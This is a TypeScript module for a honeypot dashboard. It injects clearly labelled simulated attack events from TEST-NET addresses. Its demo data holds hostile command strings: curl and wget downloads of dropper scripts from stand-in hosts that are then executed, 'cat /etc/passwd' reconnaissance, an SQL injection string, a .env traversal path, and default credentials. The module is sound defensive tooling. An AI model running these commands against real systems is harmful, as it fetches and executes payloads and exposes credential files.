import { db } from './db.ts';
import { processIncomingEvent } from './engine.ts';
import type { DemoStatus } from '../shared/types.ts';

type DemoStep = {
  honeypotId: string;
  eventCategory: string;
  summary: string;
  commandOrPath: string | null;
  rawPayload: Record<string, unknown>;
};

interface DemoScenario {
  key: string;
  sourceIp: string;
  sourceCountry: string;
  sourceCity: string;
  latitude: number | null;
  longitude: number | null;
  geoVerified: boolean;
  steps: DemoStep[];
}

// Clearly marked simulated RFC 5737 / TEST-NET demo scenarios
const DEMO_SCENARIOS: DemoScenario[] = [
  {
    key: 'ssh-stage',
    sourceIp: '198.51.100.42',
    sourceCountry: 'Simulated Origin (TEST-NET-2)',
    sourceCity: 'Unverified / Demo',
    latitude: 50.1109,
    longitude: 8.6821,
    geoVerified: false,
    steps: [
      {
        honeypotId: 'hp-cowrie-ssh',
        eventCategory: 'cowrie.session.connect',
        summary: 'Simulated SSH handshake opened on Cowrie SSH Decoy (port 2222).',
        commandOrPath: null,
        rawPayload: { eventid: 'cowrie.session.connect', src_port: 51422, sensor: 'demo-cowrie-ssh' },
      },
      {
        honeypotId: 'hp-cowrie-ssh',
        eventCategory: 'cowrie.login.failed',
        summary: 'Simulated SSH authentication failure for user "root".',
        commandOrPath: 'root / admin123',
        rawPayload: { eventid: 'cowrie.login.failed', username: 'root', password_len: 8 },
      },
      {
        honeypotId: 'hp-cowrie-ssh',
        eventCategory: 'cowrie.login.failed',
        summary: 'Simulated repeated SSH authentication failure for user "ubuntu".',
        commandOrPath: 'ubuntu / ubuntu2024',
        rawPayload: { eventid: 'cowrie.login.failed', username: 'ubuntu', password_len: 10 },
      },
      {
        honeypotId: 'hp-cowrie-ssh',
        eventCategory: 'cowrie.login.failed',
        summary: 'Simulated third consecutive SSH login failure for user "deploy".',
        commandOrPath: 'deploy / deploy@123',
        rawPayload: { eventid: 'cowrie.login.failed', username: 'deploy', password_len: 10 },
      },
      {
        honeypotId: 'hp-cowrie-ssh',
        eventCategory: 'cowrie.login.success',
        summary: 'Simulated decoy shell access granted inside isolated Cowrie sandbox.',
        commandOrPath: 'ops / P@sswordDecoy',
        rawPayload: { eventid: 'cowrie.login.success', username: 'ops' },
      },
      {
        honeypotId: 'hp-cowrie-ssh',
        eventCategory: 'cowrie.command.input',
        summary: 'Simulated reconnaissance command executed in Cowrie SSH sandbox.',
        commandOrPath: 'uname -a && whoami && cat /etc/passwd',
        rawPayload: { eventid: 'cowrie.command.input', input: 'uname -a && whoami && cat /etc/passwd' },
      },
      {
        honeypotId: 'hp-cowrie-ssh',
        eventCategory: 'cowrie.session.file_download',
        summary: 'Simulated payload retrieval attempt via curl in Cowrie SSH Decoy.',
        commandOrPath: 'curl -s http://198.51.100.99/dropper.sh -o /tmp/init.sh && chmod +x /tmp/init.sh',
        rawPayload: { eventid: 'cowrie.session.file_download', url: 'http://198.51.100.99/dropper.sh' },
      },
    ],
  },
  {
    key: 'web-portal-probe',
    sourceIp: '203.0.113.77',
    sourceCountry: 'Simulated Origin (TEST-NET-3)',
    sourceCity: 'Unverified / Demo',
    latitude: 1.3521,
    longitude: 103.8198,
    geoVerified: false,
    steps: [
      {
        honeypotId: 'hp-web-portal',
        eventCategory: 'web_portal.login.failed',
        summary: 'Simulated credential spray against Fake Enterprise SSO Portal.',
        commandOrPath: '/decoy-portal/login (admin@corp-demo.local)',
        rawPayload: { path: '/decoy-portal/login', method: 'POST', user_agent: 'python-requests/2.31' },
      },
      {
        honeypotId: 'hp-web-portal',
        eventCategory: 'web_portal.sqli_probe',
        summary: 'Simulated SQL injection probe submitted in decoy SSO username field.',
        commandOrPath: "' OR 1=1 --",
        rawPayload: { path: '/decoy-portal/login', payload: "' OR 1=1 --", field: 'username' },
      },
      {
        honeypotId: 'hp-web-portal',
        eventCategory: 'web_portal.traversal_probe',
        summary: 'Simulated path traversal probe requesting configuration files.',
        commandOrPath: '/decoy-portal/../../.env',
        rawPayload: { path: '/decoy-portal/../../.env', method: 'GET', status: 403 },
      },
    ],
  },
  {
    key: 'telnet-iot',
    sourceIp: '192.0.2.154',
    sourceCountry: 'Simulated Origin (TEST-NET-1)',
    sourceCity: 'Unverified / Demo',
    latitude: 37.7749,
    longitude: -122.4194,
    geoVerified: false,
    steps: [
      {
        honeypotId: 'hp-cowrie-telnet',
        eventCategory: 'cowrie.login.failed',
        summary: 'Simulated Telnet default credential attempt (root / xc3511).',
        commandOrPath: 'root / xc3511',
        rawPayload: { eventid: 'cowrie.login.failed', protocol: 'telnet', username: 'root' },
      },
      {
        honeypotId: 'hp-cowrie-telnet',
        eventCategory: 'cowrie.command.input',
        summary: 'Simulated BusyBox architecture reconnaissance on Telnet decoy.',
        commandOrPath: 'busybox && ip addr && ps aux',
        rawPayload: { eventid: 'cowrie.command.input', input: 'busybox && ip addr && ps aux' },
      },
      {
        honeypotId: 'hp-cowrie-telnet',
        eventCategory: 'cowrie.command.input',
        summary: 'Simulated shell script staging attempt over wget on Telnet decoy.',
        commandOrPath: 'wget http://192.0.2.200/bins.sh -O /tmp/bins.sh && sh /tmp/bins.sh',
        rawPayload: { eventid: 'cowrie.command.input', input: 'wget http://192.0.2.200/bins.sh' },
      },
    ],
  },
  {
    key: 'scada-modbus',
    sourceIp: '198.51.100.188',
    sourceCountry: 'Simulated Origin (TEST-NET-2)',
    sourceCity: 'Unverified / Demo',
    latitude: 51.5072,
    longitude: -0.1276,
    geoVerified: false,
    steps: [
      {
        honeypotId: 'hp-scada-api',
        eventCategory: 'scada.register_read',
        summary: 'Simulated unauthorized Modbus holding register enumeration on SCADA decoy.',
        commandOrPath: 'GET /api/decoy/scada/registers?unit=1&range=40001-40020',
        rawPayload: { unit_id: 1, action: 'read_registers', range: '40001-40020' },
      },
      {
        honeypotId: 'hp-scada-api',
        eventCategory: 'scada.write_register',
        summary: 'Simulated unauthorized actuator setpoint write request on SCADA/API decoy.',
        commandOrPath: 'POST /api/decoy/scada/command (write_register=40004, value=999)',
        rawPayload: { unit_id: 1, action: 'write_register', register: 40004, value: 999 },
      },
    ],
  },
];

let timer: NodeJS.Timeout | null = null;
let startedAt: string | null = null;
let activeScenarioIdx = 0;
let activeStepIdx = 0;
let activeSessionHints = new Map<string, string>();
let statusBroadcaster: ((status: DemoStatus) => void) | null = null;
let resetBroadcaster: ((cleared: number) => void) | null = null;

export function registerDemoBroadcasters(
  onStatus: (status: DemoStatus) => void,
  onReset: (cleared: number) => void
): void {
  statusBroadcaster = onStatus;
  resetBroadcaster = onReset;
}

export function getDemoStatus(): DemoStatus {
  const simEvents = (
    db.prepare('SELECT COUNT(*) as cnt FROM events WHERE is_simulated = 1').get() as { cnt: number }
  ).cnt;
  const simSessions = (
    db.prepare('SELECT COUNT(*) as cnt FROM sessions WHERE is_simulated = 1').get() as { cnt: number }
  ).cnt;
  const realEvents = (
    db.prepare('SELECT COUNT(*) as cnt FROM events WHERE is_simulated = 0').get() as { cnt: number }
  ).cnt;

  return {
    running: timer !== null,
    startedAt,
    simulatedEvents: simEvents,
    simulatedSessions: simSessions,
    realEvents,
  };
}

function emitNextSimulatedEvent(): void {
  const scenario = DEMO_SCENARIOS[activeScenarioIdx % DEMO_SCENARIOS.length];
  const step = scenario.steps[activeStepIdx % scenario.steps.length];
  const sessionKey = `${scenario.key}`;

  if (activeStepIdx === 0 || !activeSessionHints.has(sessionKey)) {
    activeSessionHints.set(
      sessionKey,
      `demo-${scenario.key}-${Date.now().toString(36)}`
    );
  }

  try {
    const hp = db
      .prepare('SELECT monitoring_enabled, status FROM honeypots WHERE id = ?')
      .get(step.honeypotId) as { monitoring_enabled: number; status: string } | undefined;

    if (hp && hp.monitoring_enabled === 1 && hp.status !== 'paused') {
      processIncomingEvent({
        honeypotId: step.honeypotId,
        sessionHint: activeSessionHints.get(sessionKey),
        sourceIp: scenario.sourceIp,
        sourceCountry: scenario.sourceCountry,
        sourceCity: scenario.sourceCity,
        latitude: scenario.latitude,
        longitude: scenario.longitude,
        geoVerified: scenario.geoVerified,
        eventCategory: step.eventCategory,
        summary: step.summary,
        commandOrPath: step.commandOrPath,
        rawPayload: { ...step.rawPayload, simulated: true },
        isSimulated: true,
      });
    }
  } catch {
    // Ignore paused honeypot errors during demo ticks
  }

  activeStepIdx += 1;
  if (activeStepIdx >= scenario.steps.length) {
    activeStepIdx = 0;
    activeSessionHints.delete(sessionKey);
    activeScenarioIdx = (activeScenarioIdx + 1) % DEMO_SCENARIOS.length;
  }
}

export function startDemoSimulation(): DemoStatus {
  if (!timer) {
    startedAt = new Date().toISOString();
    // Emit one immediately so the user sees instant feedback
    emitNextSimulatedEvent();
    timer = setInterval(() => {
      emitNextSimulatedEvent();
    }, 3200);
  }
  const status = getDemoStatus();
  if (statusBroadcaster) statusBroadcaster(status);
  return status;
}

export function stopDemoSimulation(): DemoStatus {
  if (timer) {
    clearInterval(timer);
    timer = null;
  }
  startedAt = null;
  const status = getDemoStatus();
  if (statusBroadcaster) statusBroadcaster(status);
  return status;
}

export function injectTestBurst(): { injected: number; status: DemoStatus } {
  let injected = 0;
  const burstBatch: { scenario: DemoScenario; step: DemoStep; sessionHint: string }[] = [
    {
      scenario: DEMO_SCENARIOS[0],
      step: DEMO_SCENARIOS[0].steps[1],
      sessionHint: `demo-burst-ssh-${Date.now().toString(36)}`,
    },
    {
      scenario: DEMO_SCENARIOS[0],
      step: DEMO_SCENARIOS[0].steps[5],
      sessionHint: `demo-burst-ssh-${Date.now().toString(36)}`,
    },
    {
      scenario: DEMO_SCENARIOS[0],
      step: DEMO_SCENARIOS[0].steps[6],
      sessionHint: `demo-burst-ssh-${Date.now().toString(36)}`,
    },
    {
      scenario: DEMO_SCENARIOS[1],
      step: DEMO_SCENARIOS[1].steps[1],
      sessionHint: `demo-burst-web-${Date.now().toString(36)}`,
    },
    {
      scenario: DEMO_SCENARIOS[2],
      step: DEMO_SCENARIOS[2].steps[2],
      sessionHint: `demo-burst-telnet-${Date.now().toString(36)}`,
    },
    {
      scenario: DEMO_SCENARIOS[3],
      step: DEMO_SCENARIOS[3].steps[1],
      sessionHint: `demo-burst-scada-${Date.now().toString(36)}`,
    },
  ];

  for (const item of burstBatch) {
    try {
      processIncomingEvent({
        honeypotId: item.step.honeypotId,
        sessionHint: item.sessionHint,
        sourceIp: item.scenario.sourceIp,
        sourceCountry: item.scenario.sourceCountry,
        sourceCity: item.scenario.sourceCity,
        latitude: item.scenario.latitude,
        longitude: item.scenario.longitude,
        geoVerified: item.scenario.geoVerified,
        eventCategory: item.step.eventCategory,
        summary: item.step.summary,
        commandOrPath: item.step.commandOrPath,
        rawPayload: { ...item.step.rawPayload, simulated: true, burst: true },
        isSimulated: true,
      });
      injected += 1;
    } catch {
      // Skip paused honeypot
    }
  }

  const status = getDemoStatus();
  if (statusBroadcaster) statusBroadcaster(status);
  return { injected, status };
}

export function resetDemoData(): { clearedEvents: number; status: DemoStatus } {
  stopDemoSimulation();
  activeScenarioIdx = 0;
  activeStepIdx = 0;
  activeSessionHints.clear();

  let clearedEvents = 0;
  const tx = db.transaction(() => {
    const countRow = db
      .prepare('SELECT COUNT(*) as cnt FROM events WHERE is_simulated = 1')
      .get() as { cnt: number };
    clearedEvents = countRow.cnt;

    db.prepare('DELETE FROM events WHERE is_simulated = 1').run();
    db.prepare('DELETE FROM sessions WHERE is_simulated = 1').run();

    // Recompute real interaction counts on honeypots so real collected telemetry is preserved accurately
    db.prepare(`
      UPDATE honeypots SET
        interaction_count = (SELECT COUNT(*) FROM events WHERE events.honeypot_id = honeypots.id),
        last_activity = (SELECT MAX(timestamp) FROM events WHERE events.honeypot_id = honeypots.id)
    `).run();
  });

  tx();

  if (resetBroadcaster) resetBroadcaster(clearedEvents);
  const status = getDemoStatus();
  if (statusBroadcaster) statusBroadcaster(status);
  return { clearedEvents, status };
}
